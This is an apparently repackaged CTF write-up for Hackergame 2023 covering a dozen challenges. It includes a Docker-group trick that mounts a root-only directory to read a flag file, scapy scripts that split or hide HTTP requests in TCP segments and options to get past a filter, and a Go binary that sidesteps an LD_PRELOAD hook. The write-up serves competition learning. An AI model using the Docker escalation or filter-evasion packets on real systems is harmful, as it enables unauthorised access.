# Hackergame 启动

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-AE3DC1DFDC3918B5`
> Repository: USTC-Hackergame/hackergame2023-writeups
> Original path: players/Cyunrei/README.md
> Source: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Cyunrei/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: forensics

**Category:** `forensics`
**Subcategory:** `network_forensics`
**Platform:** Unknown
**Difficulty:** 

## Description

今年竟然可以展示测试分数，~~这样就可以暴力枚举了~~。 前两道题暴力枚举结果是 12 和 23。 第三个经过 Google 搜索可以得到 CONFIG_TCP_CONG_BBR。 最后一个利用 CHAT GPT 把带有计算机相关会议（尤其是编程语言的）例举出来，然后枚举带入可得 ECOOP。

## Concept

今年竟然可以展示测试分数，~~这样就可以暴力枚举了~~。 前两道题暴力枚举结果是 12 和 23。 第三个经过 Google 搜索可以得到 CONFIG_TCP_CONG_BBR。 最后一个利用 CHAT GPT 把带有计算机相关会议（尤其是编程语言的）例举出来，然后枚举带入可得 ECOOP。

## Objective

Reproduce the documented solution for Hackergame 启动 and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- 题目 1-2
- 组委会模拟器
- 没有状态……哈？
- Docker for Everyone

## Tools

python, file, wireshark, john, git, docker

## Phases

### analysis: 题目 1-2

使用使 Google Lens 反查图片，发现一那块奖牌其实是诺奖奖牌，还是物理和化学奖的。通过 M.KOSHIBA 定位到获得主是 Masatoshi Koshiba（东京大学）。访问东京大学的诺贝尔奖展览 Science Gallery The University of Tokyo，可以确定最晚出生的是 Takaaki Kajita，1959 年生。获得诺奖那年是 2015 年，根据 Wikipedia 提供的信息： 从信息中可以肯定获得诺奖时所在的机构是 ICRR。 通过第二张图片学长脖子上的挂绳中的 STATPHYS28 确定学长这时应该在参加这个活动。进入活动 官网，官网展示的时间是和地点分别是： 利通小时间段范围枚举，可以得到当时的日期是 2023-08-10，提交答案获得 flag。

**Expected:** He became director of the Center for Cosmic Neutrinos at the Institute for Cosmic Ray Research (ICRR) in 1999. As of 2017, he is a Principal Investigator at the Institute for the Physics and Mathematics of the Universe in Tokyo, and Director of ICRR.
...
DATE Date August 7th-11th, 2023

VENUE On-site : The University of Tokyo, Hongo campus, Tokyo, Japan

### analysis: 组委会模拟器

这个就是写请求的问题了，上代码： 执行后自动获得 flag。

```python
import json  
import time  
  
import requests  
  
session = requests.Session()  
  
initial_cookies = {  
    "session": ""}  
session.cookies.update(initial_cookies)  
  
response = session.post("http://{target_ip}:10021/api/getMessages")  
response.encoding = 'utf-8'  
data = json.loads(response.text)  
results = {}  
for i, message in enumerate(data["messages"]):  
    if "text" in message and "hack[" in message["text"]:  
        results[i] = {'delay': message["delay"], 'text': message["text"]}  
  
init_time = time.time()  
  
for id, v in results.items():  
    send_time = init_time + v['delay']  
    current_time = time.time()  
    delay_seconds = send_time - current_time  
    if delay_seconds > 0:  
        time.sleep(delay_seconds)  
    payload = {'id': id}  
    headers = {'Content-Type': 'application/json'}  
    response = session.post('http://{target_ip}:10021/api/deleteMessage', data=json.dumps(payload), headers=headers)  
    response.encoding = 'utf-8'  
    if response.status_code == 200:  
        print(f"Sent ID {id} at {send_time} seconds.")  
        print(f"Response content: {json.loads(response.text)}")  
    else:  
        print(response.text)  
        print(f"Failed to send ID {id} at {send_time} seconds. Status code: {response.status_code}")  
  
response = session.post('http://{target_ip}:10021/api/getflag')  
print(response.text)  
session.close()
```

### analysis: 没有状态……哈？

纯自己想出来的有问题的请求，在这之前都不知道有没状态这一说。~~没想到我这 BUG 体质还能在这道题用上~~。

**Expected:** GET / \r\n
Host: example.com\r\n\r\n

### analysis: Docker for Everyone

刚开始用 docker 的时候也注意到了有 docker 组用户会获得读取仅 root 用户才可以读取文件的权限问题。所以这道题就对我来说很简单了。

```bash
cd /            #进入根目录
ls -la          #查看flag链接指向位置
docker run -it --rm -v /dev/shm/:/x/ alpine #挂载flag父文件夹到容器并启动
cd /x           #进入挂载目录
cat /flag       #读取flag
```

### analysis: 惜字如金 2.0

这道题按照规则反着推就可以了，字典里字符串下载下来的都是 23 位长度，但实际上要求是 24 位。可以先把 get_code_dict() 外的调用 check_equals 的函数注释掉，然后可以试着手动按照规则反向补全就可以了。因为按照规则反向符合的补全的地方有很多，这里可以采用一些无用的字符作为补全比如说 _ 字符，可以先尝试用 _ 对原有字符进行替换，然后发现他会不会影响解密的结果，然后不影响就替换。然后尝试多补全几次就得到下面的代码。之后你会发现其实被惜字如金化后的某些字符是不参与到解密运算的，就比如下面代码中带有 _ 的字符。

```python
def check_equals(left, right):  
    if left != right: exit(1)  
  
  
def get_code_dict():  
    code_dict = []  
    code_dict += ['nymeh1niwemflcir}echaet_']
    code_dict += ['a3g7}kidgojernoetlsup?h_']
    code_dict += ['ulwe!f5soadrhwnrsnstnoeq']  
    code_dict += ['cte{l-findiehaai{oveatas']  
    code_dict += ['tye9kxborszstguyd?!blm-p']  
    check_equals(set(len(s) for s in code_dict), {24})  
    return ''.join(code_dict)  
  
  
def decrypt_data(input_codes):  
    cod_dict = get_code_dict()  
    output_chars = [cod_dict[c] for c in input_codes]  
    return ''.join(output_chars)  
  
  
if __name__ == '__main__':  
    flag = decrypt_data([53, 41, 85, 109, 75, 1, 33, 48, 77, 90,  
                         17, 118, 36, 25, 13, 89, 90, 3, 63, 25,  
                         31, 77, 27, 60, 3, 118, 24, 62, 54, 61,  
                         25, 63, 77, 36, 5, 32, 60, 67, 113, 28])  
    check_equals(flag.index('<REDACTED_FLAG>'), len(flag) - 1)  
    print(flag)
```

### analysis: 🪐 高频率星球

通过 asciinema cat asciinema_restore.rec 可以得到： 执行 asciinema cat asciinema_restore.rec > flag.js，然后编辑这个文件 code --disable-extensions flag.js。把带有控制字符的文本全部删掉就可以了，然后执行 node flag.js 获得 flag。

Documented artifact:
%
stage % sha256sum flag.js
6bbbb91b7adc465fa086ec4ad453bca38beef9967800bf24d046a27b8cb70042  flag.js
%
stage % less flag.js
stage % echo "Execute flag.js with nodejs to get the flag"
Execute flag.js with nodejs to get the flag
%
stage % node flag.js
%
stage %

### analysis: Accepted

这个我特地去官网把训练集和验证集下载下来，找关于 accepted 的上下文，然后按照最相关最大的七位数字以下的单词及其变体带入，最后人工试了 n 次（累死了），发现 Apology 可以让他说出 accepted. She was so happy and excited. She thanked the old man and ran off to show her friends her new toy. 获得 flag。 期间还发现一些有意思的东西。也尝试带入过人名，不过没什么效果。不过 Moral 这个东西就比较有意思了。可以加入前缀得到一些有意思的东西： 就比较神奇，不过不知道用暴力使用 X+Moral 会不会得到 accepted。

Documented artifact:
> Moral
> of the story: Always be careful and never take risks that could be dangerous.

> AMoral
> The moral of the story is: Listen to your parents and be careful.

> BMoral
> of the story: The moral of the story is: Be kind and respectful to others, even if they are different from you. You never

> CMoral
> of the story: it is important to be careful and not take unnecessary risks.

**Expected:** show her friends her new toy.

### analysis: 🪐 流式星球

分析代码发现生成视频的代码把视频的维度经过一些列运算给展平了，而且展平后随机截断了后面的一定范围的数据。但是通过 print 展平后的数据发现后面的元素都为 0。也就是可以通过随机添加 0 再 reshape 展平后的数据。但这样做可能过于麻烦，因为基于推测的长宽还要符合添加 0 后的数据才能 reshape。所以不妨换一个思路，一帧一帧的看视频。通过生成代码的视频的断言语句可以推断视频的长宽不是 10 的倍数，然后暴力枚举视频的宽度，最后确定在 427（~~怎么是邦邦~~）。然后可以通过 offset 进行抽帧来查看视频。最后可以展示视频中带有 flag 帧的代码：

```python
import cv2
import numpy as np

def generate_first_frame(data, frame_width, frame_height, offset):
    frame_size = frame_width * frame_height * 3
    start = frame_size * offset
    end = start + frame_size
    frame_data = data[start:end]

    return np.frombuffer(frame_data, dtype=np.uint8).reshape((frame_height, frame_width, 3))

if __name__ == "__main__":
    frame_width = 427
    frame_height = 1000
    frame_offset = 66
    with open("video.bin", "rb") as file:
        data = file.read()
    first_frame = generate_first_frame(data, frame_width, frame_height, frame_offset)
    cv2.imwrite("frame.jpg", first_frame)
```

### analysis: 小试牛刀

使用 pngout，把压缩完图片提交上去就可以获取 flag 了。

Documented artifact:
pngout image.png 
 In:    5845 bytes               image.png -c2 -f5
Out:    1262 bytes               image.png -c3 -f0 -d2, 3 colors
Chg:   -4583 bytes ( 21% of original)

### analysis: 我的 POST

用 scapy 模拟 TCP 分段数据包，将 POST 错开为 PO 和 ST，wireshark 抓包获取 flag。

```python
from scapy.all import *  
  
DST = '{target_ip}'  
DPORT = 18080  
HTTP_REQUEST = b'POST / HTTP/1.1\r\nHost: \r\nContent-Length: 101\r\n\r\n token'  
syn = IP(dst=DST) / TCP(sport=random.randint(1024, 65535), dport=DPORT, flags='S')  
syn_ack = sr1(syn)  
  
first_segment = IP(dst=DST)/TCP(dport=DPORT, sport=syn_ack[TCP].dport,  
                            seq=syn_ack[TCP].ack, ack=syn_ack[TCP].seq + 1, flags='PA') / Raw(load=HTTP_REQUEST[:2])  
  
first_segment_ack = sr1(first_segment)  
  
second_segment = IP(dst=DST)/TCP(dport=DPORT, sport=first_segment_ack[TCP].dport,  
                            seq=first_segment_ack[TCP].ack, ack=first_segment_ack[TCP].seq + 1, flags='PA') / Raw(load=HTTP_REQUEST[2:])  
  
send(second_segment)
```

### analysis: 我的 GET

这个就需要向 TCP 头部 塞东西了，问问 CHAT GPT 发现唯一可以塞入的就是 OPTION 字段，把 GET / HTTP 塞到 TCP 头部 的 OPTION 里面就可以了，这里 SYN 请求也要放进去，不然刚开始握手就会被 RST。同样请求发送完毕，wireshark 查看 flag。

```python
from scapy.all import *  
  
DST = '{target_ip}'  
DPORT = 18082  
HTTP_REQUEST = b'POST / HTTP/1.1\r\nHost: \r\nContent-Length: 101\r\n\r\ntoken'  
  
syn = IP(dst=DST) / TCP(sport=random.randint(1024, 65535), dport=DPORT, flags='S', options=[(253, b'GET / HTTP')])  
syn_ack = sr1(syn)  
  
request = IP(dst=DST) / TCP(dport=DPORT, sport=syn_ack[TCP].dport,  
                            seq=syn_ack[TCP].ack, ack=syn_ack[TCP].seq + 1, flags='A',  
                            options=[(253, b'GET / HTTP')]) / Raw(load=HTTP_REQUEST)  
  
send(request)
```

### analysis: LD_PRELOAD, love!

之前写 golang 遇到调用过系统 lib 这类问题，于是发现用 golang 启用 CGGO 编译，就不会用到系统的 lib 了。 编译命令：CGO_ENABLED=1 GOOS=linux GOARCH=amd64 go build -o x main.go，golang 代码： 编译后提交获得 flag。

```go
package main

import (
	"fmt"
	"io/ioutil"
	"os"
)

func main() {
	file, err := os.Open("/flag")
	if err != nil {
		return
	}
	defer file.Close()

	content, err := ioutil.ReadAll(file)
	if err != nil {
		return
	}

	fmt.Println(string(content))
}
```

## Source

- Repository: `USTC-Hackergame/hackergame2023-writeups`
- Path: `players/Cyunrei/README.md`
- Commit: `8e142735f69af817f0ce323fac6dfc576dd8f8ef`
- URL: https://github.com/USTC-Hackergame/hackergame2023-writeups/blob/8e142735f69af817f0ce323fac6dfc576dd8f8ef/players/Cyunrei/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
